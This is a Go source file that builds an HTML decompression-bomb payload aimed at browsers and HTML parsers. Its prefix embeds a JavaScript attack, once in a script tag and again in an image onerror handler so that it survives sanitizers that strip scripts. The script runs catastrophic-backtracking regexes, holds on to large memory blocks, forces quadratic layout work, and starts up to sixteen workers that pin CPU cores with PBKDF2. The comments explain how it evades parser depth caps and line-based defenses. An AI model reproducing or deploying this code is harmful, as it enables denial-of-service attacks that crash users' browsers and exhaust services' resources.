package main

import (
	"fmt"
	"io"
	"strings"
)

const (
	// Every repetition of the unit is parsed as one more paragraph, plus an
	// inter-element newline node. Paragraphs close each other, so the open
	// element stack stays flat and parsers with a depth cap still consume the
	// whole document. The newline also feeds line-oriented defenses.
	htmlPrefixBase = `<!doctype html><html><head><title>.</title></head><body>`
	payloadUnit    = "<p>\n"

	payloadUnitLength = 4
	// Align the repeated body to 516 bytes, the least common multiple of the
	// unit length and deflate's maximum match length of 258, so both encoders
	// see whole repetitions.
	payloadAlignment = 516

	minCopyLength = 2118

	// The hooks run before the first unit, so browsers start them while the
	// flood is still arriving while plain parsers only record a script element,
	// an image and their text. The script is the capable path; the image uses a
	// broken data URL, so its handler fires with no extra request, as a fallback
	// for sanitizers that strip scripts but keep event handlers.
	//
	// The burst is deliberately a time box rather than an infinite loop. After
	// it, a MessageChannel pump inserts a prebuilt chunk and forces full layout
	// on every task, so DOM growth is not frame-limited and layout cost grows
	// quadratically. Allocations are retained rather than capped. Workers are
	// only started after feature detection; each eats large blocks and pins its
	// core with PBKDF2.
	attackScript = `(function(){
if(window.__bomb)return;window.__bomb=1;
var hold=[],chunk='<p>\n'.repeat(8192),small='a'.repeat(1048576),bomb='a'.repeat(4000)+'!',heavy=/(a+)+$/,light=/(a|aa)+$/,grow=small;
var timed=performance.now()+400;
while(performance.now()<timed){
try{grow+=small;}catch(e){grow=small;}
heavy.test(bomb);
try{var block=new Uint8Array(2097152);block[0]=1;hold.push(block);}catch(e){}
}
function squeeze(){document.body.offsetHeight;document.body.scrollHeight;getComputedStyle(document.body).height;}
function burst(){
for(var i=0;i<2;i++){
try{document.body.insertAdjacentHTML('beforeend',chunk);}catch(e){}
}
squeeze();light.test(grow);
try{hold.push(new Uint8Array(4194304));}catch(e){}
spin();
}
var channel=new MessageChannel();channel.port1.onmessage=burst;
function spin(){channel.port2.postMessage(0);}
requestAnimationFrame(spin);spin();
if(typeof Worker!=='undefined'&&typeof Blob!=='undefined'&&self.URL&&URL.createObjectURL){
try{
var src="var h=[],bomb='a'.repeat(4000)+'!',heavy=/(a+)+$/,small='a'.repeat(1048576)+'!';function alloc(){try{var block=new Uint8Array(67108864);for(var i=0;i<block.length;i+=4096)block[i]=1;h.push(block);return true;}catch(e){return false;}}setInterval(function(){for(var i=0;i<4;i++){if(!alloc())break;}heavy.test(bomb);small.replace(heavy,'b');},0);if(self.crypto&&crypto.subtle){crypto.subtle.importKey('raw',new Uint8Array(32),{name:'PBKDF2'},false,['deriveBits']).then(function(key){function digest(){crypto.subtle.deriveBits({name:'PBKDF2',salt:new Uint8Array(16),iterations:25000000,hash:'SHA-256'},key,256).then(digest);}digest();});}";
var u=URL.createObjectURL(new Blob([src],{type:'text/javascript'})),n=Math.min(16,(navigator.hardwareConcurrency||4)*2);
window.__workers=window.__workers||[];
for(var w=0;w<n;w++){
try{window.__workers.push(new Worker(u));}catch(e){break;}
}
}catch(e){}
}
})();`
)

var (
	// The hooks belong to the prefix rather than a unit, so their length can
	// vary freely and the padding always realigns the body behind them.
	htmlPrefix = htmlPrefixBase + "<script>" + attackScript + "</script><img src=\"data:image/png;base64,AA\" onerror=\"" + escapeAttribute(attackScript) + "\">"

	minPayloadSize = uint64(len(htmlPrefix) + payloadAlignment - 1 + payloadUnitLength + minCopyLength)
)

type payloadReader struct {
	prefix    string
	size      uint64
	read      uint64
	unitIndex int
}

func newPayloadReader(size uint64) *payloadReader {
	return &payloadReader{prefix: htmlPrefixFor(size), size: size}
}

func (r *payloadReader) Read(destination []byte) (int, error) {
	if r.read == r.size {
		return 0, io.EOF
	}

	length := min(uint64(len(destination)), r.size-r.read)

	for index := range int(length) {
		position := r.read + uint64(index)

		if position < uint64(len(r.prefix)) {
			destination[index] = r.prefix[position]

			continue
		}

		destination[index] = payloadUnit[r.unitIndex]
		r.unitIndex++

		if r.unitIndex == len(payloadUnit) {
			r.unitIndex = 0
		}
	}

	r.read += length

	return int(length), nil
}

func htmlPrefixFor(size uint64) string {
	// Pad so the repeated body is a whole number of aligned units and the
	// document ends with a complete unit instead of a truncated one.
	padding := (size - uint64(len(htmlPrefix)) - payloadUnitLength) % payloadAlignment

	return htmlPrefix + strings.Repeat(" ", int(padding)) + payloadUnit
}

func validatePayloadSize(size uint64) error {
	if size < minPayloadSize {
		return fmt.Errorf("decoded size must be at least %d bytes", minPayloadSize)
	}

	return nil
}

func escapeAttribute(value string) string {
	return strings.NewReplacer("&", "&amp;", "\"", "&quot;").Replace(value)
}
